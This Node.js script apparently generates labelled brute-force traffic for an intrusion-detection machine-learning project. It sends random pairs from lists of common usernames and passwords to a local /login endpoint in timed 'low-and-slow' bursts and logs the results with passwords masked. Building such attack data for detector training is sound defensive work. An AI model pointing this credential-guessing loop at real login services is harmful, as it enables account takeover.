const http = require("http");
const fs = require("fs");
const path = require("path");

const SERVER_HOST = "localhost";
const SERVER_PORT = 3000;
const LOG_DIR = "/Users/meenakshikumar/Desktop/machineLearning/ids_mlProject/logs";
const LOG_FILE = path.join(LOG_DIR, "attack_brute.json");

if (!fs.existsSync(LOG_DIR)) {
  fs.mkdirSync(LOG_DIR, { recursive: true });
}

const USERNAMES = [
  "admin", "root", "administrator", "user", "test",
  "guest", "superuser", "manager", "operator", "backup",
  "admin123", "root123", "testuser", "guest123", "demo"
];

const PASSWORDS = [
  "password", "123456", "admin", "root", "letmein",
  "12345678", "qwerty", "abc123", "1234567890", "password1",
  "changeme", "welcome", "login", "pass123", "secret"
];

function sendRequest(payload, callback) {
  const data = JSON.stringify(payload);
  const options = {
    hostname: SERVER_HOST,
    port: SERVER_PORT,
    path: "/login",
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "Content-Length": Buffer.byteLength(data),
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/89.0",
      "X-Request-Label": "attack",
      "X-Attack-Type": "brute_force"
    }
  };

  const req = http.request(options, (res) => {
    let body = "";
    res.on("data", (chunk) => { body += chunk; });
    res.on("end", () => callback(null, res.statusCode, body));
  });

  req.on("error", (err) => callback(err));
  req.write(data);
  req.end();
}

function runBruteForce(attempts = 50, burstCount = 5, burstDelay = 8000) {
  const logs = [];
  let completed = 0;
  let burstIndex = 0;
  
  console.log(`Starting low-and-slow brute force (${attempts} attempts in bursts)...`);
  
  function runBurst() {
    const burstSize = Math.min(burstCount, attempts - burstIndex);
    
    for (let i = 0; i < burstSize; i++) {
      const usernameIdx = Math.floor(Math.random() * USERNAMES.length);
      const passwordIdx = Math.floor(Math.random() * PASSWORDS.length);
      
      const delay = Math.floor(Math.random() * 100) + 20;
      
      setTimeout(() => {
        const payload = {
          username: USERNAMES[usernameIdx],
          password: PASSWORDS[passwordIdx]
        };
        
        sendRequest(payload, (err, statusCode, body) => {
          logs.push({
            timestamp: new Date().toISOString(),
            type: "brute_force",
            endpoint: "/login",
            payload: { username: payload.username, password: "***" },
            payload_length: JSON.stringify(payload).length,
            status: statusCode || "error",
            error: err ? err.message : null,
            attempt_number: burstIndex + i + 1
          });
          
          completed++;
          
          if (completed === attempts) {
            saveLogs(logs);
          }
        });
      }, delay);
    }
    
    burstIndex += burstSize;
    
    if (burstIndex < attempts) {
      setTimeout(runBurst, burstDelay);
    }
  }
  
  runBurst();
}

function saveLogs(logs) {
  fs.writeFileSync(LOG_FILE, JSON.stringify(logs, null, 2));
  console.log(`Brute force simulation complete. ${logs.length} attempts logged.`);
}

runBruteForce(20, 4, 2500);
